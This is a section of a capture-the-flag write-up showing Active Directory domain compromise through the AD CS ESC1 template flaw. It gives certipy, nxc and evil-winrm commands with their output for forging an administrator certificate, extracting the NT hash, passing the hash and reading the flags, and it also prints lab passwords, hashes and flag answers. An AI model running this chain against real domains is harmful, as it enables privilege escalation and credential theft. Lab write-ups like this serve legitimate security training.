# 5. Domain Compromise — ESC1 Exploitation

## Requesting a certificate as svc_ca

With `svc_ca`'s password reset in hand, its enrollment rights on `Welcome-Template` were exploited. The template allows the enrollee to supply their own Subject/SAN
(`EnrolleeSuppliesSubject: True`), has a Client Authentication EKU, requires no manager approval, and requires zero authorized signatures — the standard ESC1 shape.

```bash
certipy req -u 'svc_ca@WELCOME.local' -p 'NewPassword123!' \
  -ca WELCOME-CA -target DC01.WELCOME.local \
  -template Welcome-Template -upn administrator@WELCOME.local

# Output
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Requesting certificate via RPC
[*] Request ID is 22
[*] Successfully requested certificate
[*] Got certificate with UPN 'administrator@WELCOME.local'
[*] Certificate has no object SID
[*] Try using -sid to set the object SID or see the wiki for more details
[*] Saving certificate and private key to 'administrator.pfx'
[*] Wrote certificate and private key to 'administrator.pfx'

```

```
Successfully requested certificate
Got certificate with UPN 'administrator@WELCOME.local'
Saving certificate and private key to 'administrator.pfx'
```

## Authenticating with the forged certificate

```bash
certipy auth -pfx administrator.pfx -dc-ip 10.1.100.241

# output
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Certificate identities:
[*]     SAN UPN: 'administrator@WELCOME.local'
[*] Using principal: 'administrator@welcome.local'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'administrator.ccache'
[*] Wrote credential cache to 'administrator.ccache'
[*] Trying to retrieve NT hash for 'administrator'
[*] Got hash for 'administrator@welcome.local': aad3b435b51404eeaad3b435b51404ee:0cf1b799460a39c852068b7c0574677a

```

```
Got TGT
Got hash for 'administrator@welcome.local':
  aad3b435b51404eeaad3b435b51404ee:0cf1b799460a39c852068b7c0574677a
```

The LM half (`aad3b435...`) is the constant placeholder for an empty/unset LM hash — not meaningful on its own. The usable credential is the **NT hash**:
`0cf1b799460a39c852068b7c0574677a`.

> **This hash is a credential artifact, not the flag itself.** It was initially submitted as a "root flag" answer and was incorrect — see
> [06-mistakes-and-lessons.md](06-mistakes-and-lessons.md). The hash is used to authenticate; the flag is a separate text file read only _after_ logging in.

## Confirming domain admin access

```bash
nxc smb 10.1.100.241 -u Administrator -H 0cf1b799460a39c852068b7c0574677a

# output
SMB         10.1.100.241    445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:WELCOME.local) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)
SMB         10.1.100.241    445    DC01             [+] WELCOME.local\Administrator:0cf1b799460a39c852068b7c0574677a (Pwn3d!)

```

```
[+] WELCOME.local\Administrator:0cf1b799460a39c852068b7c0574677a (Pwn3d!)
```

## Retrieving the flags

**User flag** — from `a.harris`'s profile after the initial WinRM foothold.

```powershell
evil-winrm-py -i 10.1.100.241 -u a.harris -p 'Welcome2025!@'
```

in the interactive shell

```powershell
dir C:\Users\a.harris\Desktop

# output
  Directory: C:\Users\a.harris\Desktop


Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-a----         9/13/2025   8:48 PM             32 user.txt

type C:\Users\a.harris\Desktop\user.txt

# output
46fa545e76f2b279ca97bd2c7f39ba12

```

**Root flag** — retrieved via pass-the-hash shell as Administrator:

```bash
evil-winrm -i 10.1.100.241 -u Administrator -H 0cf1b799460a39c852068b7c0574677a
```

```powershell
dir C:\Users\Administrator\Desktop

Directory: C:\Users\Administrator\Desktop


Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-a----         9/13/2025   5:47 PM             32 root.txt

type C:\Users\Administrator\Desktop\root.txt

# output
7fbb500e363e81691681f6880ed38631

```

Full domain compromise confirmed: valid NT hash for `Administrator`, interactive shell as `Administrator`, root flag retrieved.

---

[Next: Mistakes & Lessons →](06-mistakes-and-lessons.md)
